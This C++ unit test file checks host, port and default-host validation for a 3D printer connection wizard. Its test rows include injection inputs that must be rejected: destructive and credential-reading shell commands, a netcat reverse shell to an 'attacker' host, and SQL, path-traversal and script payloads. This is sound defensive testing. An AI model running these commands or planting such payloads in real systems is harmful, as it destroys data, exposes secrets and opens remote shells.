// Copyright (C) 2025-2026 356C LLC
// SPDX-License-Identifier: GPL-3.0-or-later
#include "utils/network_validation.h"

#include <string>

#include "../catch_amalgamated.hpp"

TEST_CASE("Wizard Connection: host validation", "[wizard][connection][validation][security]") {
    struct Row {
        std::string input;
        bool valid;
    };
    const std::string label(63, 'a');
    const std::string four = std::string(61, 'a') + "." + std::string(61, 'a') + "." +
                             std::string(61, 'a') + "." + std::string(61, 'a'); // 247 chars
    const Row rows[] = {
        {"192.168.1.1", true},
        {"255.255.255.255", true},
        {"0.0.0.0", true},
        {"256.1.1.1", false},
        {"192.168.1", false},
        {"192.168.1.1.1", false},
        {"192.168.-1.1", false},
        {"192.168..1", false},
        {".192.168.1.1", false},
        {"192.168.1.1.", false},
        {"localhost", true},
        {"a", true},
        {"PRINTER", true},
        {"3d-printer-01", true},
        {"my-printer.local", true},
        {"sub.domain.example.com", true},
        {"", false},
        {" ", false},
        {"printer ", true}, // trimmed
        {" printer", true},
        {"my printer", false},
        {"printer!", false},
        {"printer@local", false},
        {"printer#1", false},
        {"-printer", false},
        {"printer-", false},
        {"printer..local", false},
        {".printer", false},
        {"printer.", false},
        {label, true},
        {label + "a", false},
        {four, true},
        {four + "xxxxxx", false},
        // Shell, path, escape and markup injection.
        {"192.168.1.1; rm -rf /", false},
        {"localhost && echo hacked", false},
        {"printer.local | cat /etc/passwd", false},
        {"192.168.1.1`whoami`", false},
        {"$(reboot)", false},
        {"printer.local\"; DROP TABLE users; --", false},
        {"../../../etc/passwd", false},
        {"\\\\attacker\\share", false},
        {"printer.local%00", false},
        {"printer.local%0A", false},
        {"<script>alert('xss')</script>", false},
        {"192.168.1.1\"><script>alert(1)</script>", false},
    };
    for (const auto& row : rows) {
        CAPTURE(row.input);
        CHECK(is_valid_ip_or_hostname(row.input) == row.valid);
    }
}

TEST_CASE("Wizard Connection: port validation", "[wizard][connection][validation][security]") {
    struct Row {
        const char* input;
        bool valid;
    };
    const Row rows[] = {
        {"1", true},
        {"2", true},
        {"80", true},
        {"7125", true},
        {"65534", true},
        {"65535", true},
        {"0", false},
        {"65536", false},
        {"99999", false},
        {"-1", false},
        {"", false},
        {" ", false},
        {"80 ", true},
        {" 80", true},
        {"8 0", false}, // only outer space is trimmed
        {"abc", false},
        {"80a", false},
        {"a80", false},
        {"8.0", false},
        {"0x50", false},
        {"080", false},
        {"0080", false},
        {"01", false},
        {"+80", false},
        {"80!", false},
        {"80:", false},
        {":80", false},
        {"7,125", false},
        {"7125; nc -e /bin/sh attacker 4444", false},
        {"80 || true", false},
        {"$(cat /etc/passwd)", false},
        {"8080`id`", false},
        {"1337%00", false},
        {"22\n\nGET / HTTP/1.1", false},
    };
    for (const auto& row : rows) {
        CAPTURE(row.input);
        CHECK(is_valid_port(row.input) == row.valid);
    }
}

// A factory reset or --wizard re-run persists an empty moonraker_host, which must read as "not
// configured": localhost, except on Android where Moonraker is always remote.
TEST_CASE("Wizard Connection: default host resolution", "[wizard][connection][prefill]") {
    struct Row {
        const char* stored;
        bool android;
        const char* expected;
    };
    const Row rows[] = {
        {"", false, "127.0.0.1"},
        {"   ", false, "127.0.0.1"},
        {"", true, ""},
        {"192.168.1.50", false, "192.168.1.50"},
        {"printer.local", false, "printer.local"},
        {"192.168.1.50", true, "192.168.1.50"},
    };
    for (const auto& row : rows) {
        CAPTURE(row.stored, row.android);
        CHECK(helix::resolve_moonraker_host_default(row.stored, row.android) == row.expected);
    }
}
